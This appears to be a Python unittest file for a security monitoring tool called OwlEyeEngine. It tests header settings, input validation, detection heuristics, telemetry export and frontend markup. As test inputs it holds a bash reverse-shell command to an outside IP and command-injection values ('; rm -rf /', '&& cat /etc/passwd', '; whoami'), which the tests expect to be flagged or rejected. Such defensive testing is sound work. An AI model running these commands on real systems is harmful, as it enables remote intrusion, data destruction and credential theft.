"""
OwlEyeEngine - Automated Engineering, Security, Detection & Frontend Contract Tests.
Uses Python standard library unittest (zero extra test dependencies required).
"""

import importlib.util
import json
import os
import unittest
import xml.etree.ElementTree as ET
from pathlib import Path

from pydantic import ValidationError

from heuristic_analyzer import HeuristicAnalyzer
from kernel_telemetry import KernelTelemetryEngine
from security_config import (
    ALLOWED_KERNEL_SUBSYSTEMS,
    CANONICAL_BASE_URL,
    MAX_REQUEST_BODY_BYTES,
    SECURITY_HEADERS,
    BlockIPRequest,
    KillProcessRequest,
    ToggleDefenseRequest,
    build_robots_txt,
    build_sitemap_xml,
    get_cors_origins,
    validate_ip_address,
)
from telemetry_engine import TelemetryEngine

ROOT_DIR = Path(__file__).resolve().parent.parent


class TestSecurityConfigAndValidation(unittest.TestCase):
    def test_required_security_headers_present(self):
        required = {
            "Strict-Transport-Security",
            "X-Content-Type-Options",
            "X-Frame-Options",
            "Referrer-Policy",
            "Permissions-Policy",
        }
        self.assertTrue(required.issubset(set(SECURITY_HEADERS.keys())))
        self.assertEqual(SECURITY_HEADERS["X-Content-Type-Options"], "nosniff")
        self.assertEqual(SECURITY_HEADERS["X-Frame-Options"], "DENY")
        self.assertIn("max-age=", SECURITY_HEADERS["Strict-Transport-Security"])

    def test_valid_ipv4_and_ipv6_addresses(self):
        self.assertEqual(validate_ip_address("45.33.32.156"), "45.33.32.156")
        self.assertEqual(validate_ip_address("  198.51.100.7  "), "198.51.100.7")
        self.assertEqual(validate_ip_address("2001:0db8::1"), "2001:db8::1")

    def test_rejects_malformed_and_injection_ips(self):
        bad_inputs = [
            "",
            "   ",
            "999.999.999.999",
            "1.2.3.4; rm -rf /",
            "127.0.0.1 && cat /etc/passwd",
            "<script>alert(1)</script>",
            "not-an-ip",
        ]
        for candidate in bad_inputs:
            with self.subTest(candidate=candidate):
                with self.assertRaises(ValidationError):
                    BlockIPRequest(ip=candidate)

    def test_kill_process_request_bounds(self):
        valid = KillProcessRequest(pid=1337, reason="Malicious dropper")
        self.assertEqual(valid.pid, 1337)
        self.assertEqual(valid.reason, "Malicious dropper")

        for bad_pid in (0, -1, 5_000_000):
            with self.assertRaises(ValidationError):
                KillProcessRequest(pid=bad_pid)

        with self.assertRaises(ValidationError):
            KillProcessRequest(pid=42, reason="   ")

        with self.assertRaises(ValidationError):
            KillProcessRequest(pid=42, reason="x" * 201)

    def test_toggle_defense_request(self):
        req = ToggleDefenseRequest(enabled=True)
        self.assertTrue(req.enabled)

    def test_robots_txt_and_sitemap_xml(self):
        robots = build_robots_txt()
        self.assertIn("User-agent: *", robots)
        self.assertIn("Allow: /dashboard", robots)
        self.assertIn("Disallow: /api/", robots)
        self.assertIn(f"Sitemap: {CANONICAL_BASE_URL}/sitemap.xml", robots)

        sitemap = build_sitemap_xml()
        root = ET.fromstring(sitemap)
        ns = {"sm": "http://www.sitemaps.org/schemas/sitemap/0.9"}
        locs = [el.text for el in root.findall("sm:url/sm:loc", ns)]
        self.assertIn(f"{CANONICAL_BASE_URL}/", locs)
        self.assertIn(f"{CANONICAL_BASE_URL}/dashboard", locs)

    def test_cors_origins_and_limits(self):
        origins = get_cors_origins()
        self.assertIn(CANONICAL_BASE_URL, origins)
        self.assertGreaterEqual(MAX_REQUEST_BODY_BYTES, 1024)
        self.assertEqual(ALLOWED_KERNEL_SUBSYSTEMS, {"PROCESS", "NETWORK", "MEMORY", "DEFENSE"})


class TestVercelConfig(unittest.TestCase):
    def test_vercel_json_security_headers(self):
        vercel_path = ROOT_DIR / "vercel.json"
        data = json.loads(vercel_path.read_text(encoding="utf-8"))
        self.assertIn("headers", data)
        header_map = {}
        for rule in data["headers"]:
            if rule.get("source") == "/(.*)":
                for item in rule.get("headers", []):
                    header_map[item["key"]] = item["value"]

        for key in SECURITY_HEADERS:
            self.assertIn(key, header_map, f"Missing {key} in vercel.json")


class TestCoreDetectionAndTelemetry(unittest.TestCase):
    def test_heuristic_port_scan_detection(self):
        analyzer = HeuristicAnalyzer()
        conns = [{"remote": "198.51.100.42:443", "entry_point": "tcp:443"} for _ in range(5)]
        analyzer.analyze_connections(conns)
        threats = analyzer.get_recent_threats(10)
        self.assertEqual(len(threats), 1)
        self.assertEqual(threats[0]["type"], "PORT_SCAN")
        self.assertEqual(threats[0]["severity"], "HIGH")
        self.assertEqual(threats[0]["mitre"]["id"], "T1046")

    def test_heuristic_malicious_cmdline_detection(self):
        analyzer = HeuristicAnalyzer()
        analyzer.analyze_process_launch(
            {
                "pid": 9001,
                "name": "bash",
                "path": "/bin/bash",
                "cmdline": "bash -i >& /dev/tcp/45.33.32.156/4444 0>&1",
                "parent_name": "nginx",
                "user": "www-data",
            }
        )
        threats = analyzer.get_recent_threats(10)
        self.assertGreaterEqual(len(threats), 1)
        self.assertEqual(threats[0]["type"], "REVERSE_SHELL_PATTERN")
        self.assertEqual(threats[0]["severity"], "CRITICAL")

    def test_telemetry_ocsf_and_prometheus_export(self):
        k_engine = KernelTelemetryEngine(demo_mode=True, max_buffer_size=50)
        t_engine = TelemetryEngine(kernel_engine=k_engine)
        t_engine.record_telemetry_event("THREAT_PORT_SCAN", {"ip": "45.33.32.156"}, severity="HIGH")

        ocsf = t_engine.export_ocsf_batch(limit=10)
        self.assertEqual(ocsf["metadata"]["version"], "1.1.0")
        self.assertEqual(ocsf["metadata"]["total_records"], 1)

        prom = t_engine.generate_prometheus_metrics()
        self.assertIn("owleye_", prom)


class TestFrontendSEOAndAccessibility(unittest.TestCase):
    def test_landing_page_seo_jsonld_and_a11y(self):
        html = (ROOT_DIR / "landing_page" / "index.html").read_text(encoding="utf-8")
        css = (ROOT_DIR / "landing_page" / "style.css").read_text(encoding="utf-8")

        self.assertIn(f'rel="canonical" href="{CANONICAL_BASE_URL}/"', html)
        self.assertIn('property="og:title"', html)
        self.assertIn('name="twitter:card"', html)
        self.assertIn('"@type": "SoftwareApplication"', html)
        self.assertIn('class="skip-link"', html)
        self.assertIn('<main id="main-content"', html)
        self.assertIn(":focus-visible", css)
        self.assertIn("prefers-reduced-motion: reduce", css)

    def test_dashboard_seo_a11y_and_tactical_ioc_inspector(self):
        html = (ROOT_DIR / "dashboard_app" / "index.html").read_text(encoding="utf-8")
        css = (ROOT_DIR / "dashboard_app" / "style.css").read_text(encoding="utf-8")
        js = (ROOT_DIR / "dashboard_app" / "app.js").read_text(encoding="utf-8")

        self.assertIn(f'rel="canonical" href="{CANONICAL_BASE_URL}/dashboard"', html)
        self.assertIn('class="skip-link"', html)
        self.assertIn('id="main-content"', html)
        self.assertIn('aria-live="polite"', html)
        self.assertIn('role="tablist"', html)
        self.assertIn('id="iocInspectorDrawer"', html)
        self.assertIn('class="severity-triage-bar"', html)
        self.assertIn("font-variant-numeric: tabular-nums", css)
        self.assertIn(":focus-visible", css)
        self.assertIn("prefers-reduced-motion: reduce", css)
        self.assertIn("function inspectThreat(", js)
        self.assertIn("function copySelectedIOC(", js)
        self.assertIn("function filterThreatSeverity(", js)


HAS_FASTAPI_TESTCLIENT = (
    importlib.util.find_spec("fastapi") is not None
    and importlib.util.find_spec("httpx") is not None
)


@unittest.skipUnless(HAS_FASTAPI_TESTCLIENT, "fastapi + httpx not installed in local stdlib env")
class TestFastAPIRoutes(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        os.environ["OWLEYE_DEMO_MODE"] = "true"
        from fastapi.testclient import TestClient
        from web_dashboard import app

        cls.client = TestClient(app)

    def test_health_and_seo_routes(self):
        for route in ("/health", "/api/health"):
            res = self.client.get(route)
            self.assertEqual(res.status_code, 200)
            self.assertEqual(res.json()["status"], "healthy")
            for header_key in SECURITY_HEADERS:
                self.assertIn(header_key.lower(), {k.lower() for k in res.headers.keys()})

        robots = self.client.get("/robots.txt")
        self.assertEqual(robots.status_code, 200)
        self.assertIn("Sitemap:", robots.text)

        sitemap = self.client.get("/sitemap.xml")
        self.assertEqual(sitemap.status_code, 200)
        self.assertIn("application/xml", sitemap.headers.get("content-type", ""))

    def test_input_validation_rejects_bad_ip(self):
        res = self.client.post("/api/actions/block_ip", json={"ip": "1.2.3.4; whoami"})
        self.assertEqual(res.status_code, 422)


if __name__ == "__main__":
    unittest.main()
